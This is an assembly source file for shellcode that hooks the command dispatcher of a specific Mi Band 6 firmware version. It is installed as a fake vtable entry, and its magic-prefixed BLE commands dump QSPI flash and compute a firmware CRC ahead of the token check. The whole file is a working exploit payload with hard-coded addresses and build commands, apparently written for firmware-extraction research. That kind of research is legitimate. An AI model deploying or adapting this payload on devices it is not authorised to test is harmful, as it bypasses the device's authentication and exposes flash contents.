/*
 * Stage-1 read-only QSPI dump gate for the Mi Band 6 (DA14697, V1.0.6.20).
 *
 * Installed as the fake [0] entry of the command vtable at CH+0x120; the
 * dispatcher (0x51ad0) calls it with r0 = frame value before the real gate.
 * On entry SP is still the dispatcher frame base (0x519ac did
 * push {r4-r11,lr}; sub sp,#0x6c and nothing else changes SP before the
 * call).  The parsed frame lives at SP+40:
 *
 *   +0  type (3)      +4  flags       +8  value
 *   +12 xh            +13 seq         +16 total
 *   +20 tag           +24 data ptr    +28 data len
 *
 * The raw-frame object in r4 is already freed by 0x519d8, so it must not be
 * dereferenced here; the parsed struct is the live copy.
 *
 * Payload (9 bytes, fits one MTU-23 chunk):
 *   'M' '6' 'D' <addr u32 LE> <len u16 LE>   dump
 *   'M' '6' 'V' <addr u32 LE> <unused>       CRC-32 of the 2,299,460-byte
 *                                            official .fw image at addr
 *   'M' '6' 'S'                              restore the real vtable
 *
 * Anything else is passed to the real gate (0x132a4), so the hook does not
 * weaken the token check for other commands.
 *
 * The dump reads the uncached QSPI alias 0x36000000 + offset, which the stock
 * firmware itself uses for flash reads (0xd1a48).  Only offsets inside the
 * 32 MiB part are accepted; the request is clamped to the end of flash.  The
 * response body is "M6D1" + addr + data, sent through the stock response
 * builder 0x516e0, so the client can reassemble and correlate chunks.
 *
 * Position independent: the blob runs from BUF in SRAM at an address that is
 * not known at build time, so every constant is built with movw/movt.
 *
 * Build:
 *   arm-zephyr-eabi-as -mcpu=cortex-m33 -mthumb -o dump_shell.o dump_shell.S
 *   arm-zephyr-eabi-objcopy -O binary -j .text dump_shell.o dump_shell.bin
 */

    .syntax unified
    .thumb
    .section .text
    .global _start
_start:
    mov     r12, sp                 @ dispatcher frame base
    push    {r4-r11, lr}
    sub     sp, #4                  @ 8-byte align for the calls below

    mov     r8, r12                 @ parsed-frame base
    mov     r9, r0                  @ value
    mov     r10, r7                 @ connection handle
    mov     r11, r6                 @ CH

    ldrb    r0, [r8, #40]           @ parsed type
    cmp     r0, #3
    bne     real_gate
    ldrb    r0, [r8, #44]           @ flags
    lsls    r0, r0, #31             @ first/single chunk has bit 0
    beq     real_gate

    ldr     r4, [r8, #64]           @ data pointer (struct+24)
    ldr     r5, [r8, #68]           @ data length  (struct+28)
    cmp     r5, #9
    blo     real_gate
    @ the data pointer must be in SRAM
    movw    r0, #0x0000
    movt    r0, #0x2000
    cmp     r4, r0
    blo     real_gate
    movw    r0, #0x0000
    movt    r0, #0x2008
    cmp     r4, r0
    bhs     real_gate

    ldrb    r0, [r4]
    cmp     r0, #0x4d               @ 'M'
    bne     real_gate
    ldrb    r0, [r4, #1]
    cmp     r0, #0x36               @ '6'
    bne     real_gate
    ldrb    r0, [r4, #2]
    cmp     r0, #0x53               @ 'S' -> restore the real vtable
    beq     restore_vt
    cmp     r0, #0x56               @ 'V' -> CRC the official image
    beq     verify_crc
    cmp     r0, #0x44               @ 'D' -> dump
    bne     real_gate

    @ addr = LE u32 at payload+3
    ldrb    r6, [r4, #3]
    ldrb    r0, [r4, #4]
    lsls    r0, r0, #8
    orr     r6, r0
    ldrb    r0, [r4, #5]
    lsls    r0, r0, #16
    orr     r6, r0
    ldrb    r0, [r4, #6]
    lsls    r0, r0, #24
    orr     r6, r0

    @ len = LE u16 at payload+7
    ldrb    r7, [r4, #7]
    ldrb    r0, [r4, #8]
    lsls    r0, r0, #8
    orr     r7, r0

    @ clamp to 1016 bytes (1024-byte stack buffer minus the 8-byte header);
    @ a zero length means "full chunk".
    movw    r3, #0x3f8
    cmp     r7, r3
    bls     1f
    mov     r7, r3
1:
    cbnz    r7, 2f
    mov     r7, r3
2:
    @ accept only flash offsets below 32 MiB
    movw    r3, #0x0000
    movt    r3, #0x0200
    cmp     r6, r3
    bhs     real_gate

    @ clamp the request to the end of flash
    add     r0, r6, r7
    cmp     r0, r3
    bls     3f
    sub     r7, r3, r6
    cbnz    r7, 3f
    b       real_gate
3:
    sub     sp, #1024               @ response staging buffer

    @ header: "M6D1" + addr
    movs    r0, #0x4d
    strb    r0, [sp]
    movs    r0, #0x36
    strb    r0, [sp, #1]
    movs    r0, #0x44
    strb    r0, [sp, #2]
    movs    r0, #0x31
    strb    r0, [sp, #3]
    str     r6, [sp, #4]

    @ memcpy(sp + 8, 0x36000000 + addr, len)
    movw    r1, #0x0000
    movt    r1, #0x3600
    add     r1, r1, r6
    add     r0, sp, #8
    mov     r2, r7
    movw    r3, #0x96d3
    movt    r3, #0x0014
    blx     r3

    @ 0x516e0(handle, value, 0x32, sp, 8 + len, 0, 0)
    sub     sp, #16
    add     r1, r7, #8
    str     r1, [sp]
    movs    r1, #0
    str     r1, [sp, #4]
    str     r1, [sp, #8]
    mov     r0, r10
    mov     r1, r9
    movs    r2, #0x32
    add     r3, sp, #16
    movw    r12, #0x16e1
    movt    r12, #0x0005
    blx     r12
    add     sp, #16

    add     sp, #1024
    movs    r0, #1
    b       ret

verify_crc:
    @ addr = LE u32 at payload+3
    ldrb    r6, [r4, #3]
    ldrb    r0, [r4, #4]
    lsls    r0, r0, #8
    orr     r6, r0
    ldrb    r0, [r4, #5]
    lsls    r0, r0, #16
    orr     r6, r0
    ldrb    r0, [r4, #6]
    lsls    r0, r0, #24
    orr     r6, r0
    @ addr + 0x231644 must stay inside the 32 MiB part
    movw    r3, #0x1644
    movt    r3, #0x0023             @ 2,299,460 = size of the official .fw
    add     r0, r6, r3
    movw    r1, #0x0000
    movt    r1, #0x0200
    cmp     r0, r1
    bhi     real_gate
    @ 0x52424(0xffffffff, 0x36000000 + addr, 0x231644)
    movw    r2, #0x0000
    movt    r2, #0x3600
    add     r2, r2, r6              @ src = 0x36000000 + addr
    mov     r0, #0xffffffff         @ seed
    movw    r3, #0x2425
    movt    r3, #0x0005             @ 0x52424
    mov     r1, r2                  @ src
    movw    r2, #0x1644
    movt    r2, #0x0023             @ len = 0x231644
    blx     r3
    mvn     r0, r0                  @ final XOR, same as the host crc32
    mov     r7, r0

    @ response: "M6C1" + addr + crc (12 bytes)
    sub     sp, #16
    movs    r0, #0x4d
    strb    r0, [sp]
    movs    r0, #0x36
    strb    r0, [sp, #1]
    movs    r0, #0x43
    strb    r0, [sp, #2]
    movs    r0, #0x31
    strb    r0, [sp, #3]
    str     r6, [sp, #4]
    str     r7, [sp, #8]
    movs    r0, #0
    str     r0, [sp, #12]
    @ 0x516e0(handle, value, 0x32, sp, 12, 0, 0)
    sub     sp, #16
    movs    r0, #12
    str     r0, [sp]
    movs    r0, #0
    str     r0, [sp, #4]
    str     r0, [sp, #8]
    mov     r0, r10
    mov     r1, r9
    movs    r2, #0x32
    add     r3, sp, #16
    movw    r12, #0x16e1
    movt    r12, #0x0005
    blx     r12
    add     sp, #16
    add     sp, #16
    movs    r0, #1
    b       ret

restore_vt:
    movw    r3, #0xbc14
    movt    r3, #0x2005             @ CH + 0x120
    movw    r1, #0xdc38
    movt    r1, #0x2000             @ real vtable
    str     r1, [r3]
    movs    r0, #1
    b       ret

real_gate:
    mov     r0, r9
    movw    r3, #0x32a5
    movt    r3, #0x0001             @ 0x132a4
    blx     r3

ret:
    add     sp, #4
    pop     {r4-r11, pc}
